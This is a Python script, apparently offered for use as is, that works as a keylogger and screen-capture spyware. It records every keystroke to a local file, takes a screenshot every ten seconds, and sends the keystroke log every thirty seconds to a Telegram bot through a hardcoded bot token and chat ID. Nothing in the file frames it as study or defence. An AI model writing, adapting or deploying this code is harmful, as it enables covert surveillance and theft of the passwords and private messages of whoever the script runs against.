from pynput.keyboard import Key, Listener
from PIL import ImageGrab
import threading
import time
import os
import asyncio
import telegram

# Telegram bot token and chat ID
BOT_TOKEN = '99440906077044737805:AAHFXVARUAGGvEBjjtHFOqRuTLECVTPvaruagsoiyycpKoo'
CHAT_ID = '2096406683'

# File to log keys
log_file = "keylog.txt"
screenshot_interval = 10  # Interval in seconds to take a screenshot
send_log_interval = 30  # Interval in seconds to send log file

# Function to write keystrokes to the log file
def on_press(key):
    with open(log_file, "a") as log:
        try:
            log.write(f"{key.char}")
        except AttributeError:
            if key == Key.space:
                log.write(" ")
            elif key == Key.enter:
                log.write("\n")
            else:
                log.write(f" {key} ")

# Function to handle key release (optional, but can be useful)
def on_release(key):
    if key == Key.esc:
        # Stop listener
        return False

# Function to take screenshots at regular intervals
def take_screenshots(interval):
    while True:
        screenshot = ImageGrab.grab()
        screenshot.save(f"screenshot_{int(time.time())}.png")
        time.sleep(interval)

# Coroutine to send the log file to the Telegram bot
async def send_log_to_telegram():
    bot = telegram.Bot(token=BOT_TOKEN)
    while True:
        if os.path.exists(log_file) and os.path.getsize(log_file) > 0:
            with open(log_file, "rb") as file:
                await bot.send_document(chat_id=CHAT_ID, document=file)
        await asyncio.sleep(send_log_interval)

# Function to run the send_log_to_telegram coroutine in a separate thread
def run_telegram_bot():
    asyncio.run(send_log_to_telegram())

# Ensure the log file exists
if not os.path.exists(log_file):
    open(log_file, 'w').close()

# Start the screenshot taking function in a separate thread
screenshot_thread = threading.Thread(target=take_screenshots, args=(screenshot_interval,))
screenshot_thread.daemon = True  # Ensure thread exits when main program exits
screenshot_thread.start()

# Start the log sending function in a separate thread
log_thread = threading.Thread(target=run_telegram_bot)
log_thread.daemon = True  # Ensure thread exits when main program exits
log_thread.start()

# Setup the listener
with Listener(on_press=on_press, on_release=on_release) as listener:
    listener.join()